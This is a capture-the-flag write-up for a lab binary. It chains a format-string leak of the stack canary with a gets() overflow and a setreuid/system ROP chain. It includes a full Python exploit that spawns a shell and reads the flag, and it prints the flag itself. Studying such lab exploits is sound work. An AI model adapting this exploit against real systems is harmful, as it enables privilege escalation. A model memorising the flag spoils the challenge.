# RainFall level06 — `3jane` (Format-String Canary Leak + ret2libc)

- **Goal**: As `level06`, obtain `/home/flag06/.pass` (uid 1023).
- **Flag**: `c1t0kg9pklac7x4c7sn7iqgfppkz4usq`
- **Two vulnerabilities**: format string in `log_request` + `gets` overflow in `authenticate`.
- **Technique**: leak the **stack canary** via format string → restore the canary during the overflow + ROP (`setreuid`+`system`).
- **New barrier**: stack canary. Chain two vulnerabilities in a single process.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | **Present** | A naive overflow dies via `__stack_chk_fail` |
| NX | Enabled | ret2libc |
| PIE | None | Addresses fixed |
| CET | CPU lacks → not enforced | ROP possible |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

Flow: `main → log_request(format) → authenticate(gets+canary) → display_vault`.

---

## 2. The Two Vulnerabilities

```c
// log_request — format string
char buf[0x50];  fgets(buf, 0x40, stdin);  printf(buf);   // *** %n/%p ***

// authenticate — gets overflow + canary
char buf[0x90];  gets(buf);   // canary at rbp-0x8
```

**buf → canary = 0x90 - 0x8 = 136 bytes.** (Auth outcome irrelevant — it returns even when denied.)

---

## 3. Stage 1 — Leak the canary

```bash
echo '%15$p' | ./3jane   # Logging: 0x....00  (low byte 00 + random = canary)
```
- Our input (the ASCII of `%p %p`) shows up at `%6$` → input is the 6th arg.
- `%15$p` = canary (differs each run, low byte `00`), `%16$`=saved rbp, `%17$`=near return.

---

## 4. Stage 2 — Overflow with canary restored + ROP

```
[ 136 bytes "A" ][ leaked canary 8 ][ saved rbp 8 ][ ROP chain ]
```

ROP (same as level05, setreuid first):
```
pop rdi; 1023 ; pop rsi; 1023 ; setreuid ; pop rdi; &"/bin/sh" ; system
```
Gadgets: `pop rdi`=`0x10f78b`, `pop rsi`=dynamic search (`0x110bac`), `setreuid`=`0x1270d0`, `system`=`0x058750`, `/bin/sh`=`0x1cb42f`.

> **Key constraint**: the canary is **random per process** → leak and use it in the **same process**. Two `echo`s won't do → interactive is required. No pwntools here → implement with `subprocess` + a reader thread.

---

## 5. Exploit

```python
#!/usr/bin/env python3
import struct, sys, subprocess, re, threading, time
LIBC_PATH="/lib/x86_64-linux-gnu/libc.so.6"; LIBC_BASE=0x7ffff7c00000
TARGET="/home/level06/3jane"; FLAG_PATH="/home/flag06/.pass"
UID=1023; CANARY_FMT=b"%15$p"; PAD_TO_CANARY=136; BAD=(0x0a,)

def p64(v): return struct.pack("<Q", v)
def has_bad(a): return any(b in p64(a) for b in BAD)
def find_gadget(d,pat,base):
    i=0
    while True:
        i=d.find(pat,i+1)
        if i==-1: raise RuntimeError("no gadget")
        if not has_bad(base+i): return base+i

libc=open(LIBC_PATH,"rb").read()
POP_RDI=LIBC_BASE+0x10f78b
POP_RSI=find_gadget(libc,b"\x5e\xc3",LIBC_BASE)
SETREUID=LIBC_BASE+0x1270d0; SYSTEM=LIBC_BASE+0x058750; BIN_SH=LIBC_BASE+0x1cb42f
def rop():
    return (p64(POP_RDI)+p64(UID)+p64(POP_RSI)+p64(UID)+p64(SETREUID)
            +p64(POP_RDI)+p64(BIN_SH)+p64(SYSTEM))

buf=bytearray(); lock=threading.Lock()
def reader(s):
    while True:
        b=s.read(1)
        if not b: break
        with lock: buf.extend(b)
def wait(pat,to=5.0):
    end=time.time()+to
    while time.time()<end:
        with lock:
            m=re.search(pat,bytes(buf))
            if m: return m
        time.sleep(0.02)
    return None

p=subprocess.Popen([TARGET],stdin=subprocess.PIPE,stdout=subprocess.PIPE,
                   stderr=subprocess.STDOUT,bufsize=0)
threading.Thread(target=reader,args=(p.stdout,),daemon=True).start()

# Stage 1: leak canary
p.stdin.write(CANARY_FMT+b"\n"); p.stdin.flush()
canary=int(wait(rb"Logging:\s*(0x[0-9a-fA-F]+)").group(1),16)
sys.stderr.write(f"[+] canary = {hex(canary)}\n")

# Stage 2: overflow with canary restored + ROP
wait(rb"Access code:",3)
payload=b"A"*PAD_TO_CANARY + p64(canary) + b"B"*8 + rop()
p.stdin.write(payload+b"\n"); p.stdin.flush()

# Stage 3: drive the shell
time.sleep(0.3)
p.stdin.write(f"id; cat {FLAG_PATH}; echo === DONE ===\n".encode()); p.stdin.flush()
wait(rb"=== DONE ===",5); time.sleep(0.2)
with lock: sys.stdout.buffer.write(bytes(buf))
p.kill()
```

**Result:**
```
[+] canary = 0xfd82bc3df92ecd00
uid=1023(flag06) gid=1009(level06) ...
c1t0kg9pklac7x4c7sn7iqgfppkz4usq
=== DONE ===
```

---

## 6. Likely Q&A

- **How is the canary bypassed?** → Leak it via format string and restore the same value during the overflow → passes `__stack_chk_fail`.
- **Why in one process?** → The canary is per-process random → no `echo` pipe; interactive required.
- **Identifying the canary?** → In the `%N$p` dump, the random value whose low byte is `00`.
- **Why setreuid?** → Same as level05, to block dash's euid drop.

## References
- Canary bypass: https://ir0nstone.gitbook.io/notes/types/stack/canaries
- Format-string leak: https://axcheron.github.io/exploit-101-format-strings/

> **Fact-check**: canary position (`%15$p`), padding (136), libc offsets, flag06 uid (1023) — measured on this machine (ASLR off, glibc 2.39).
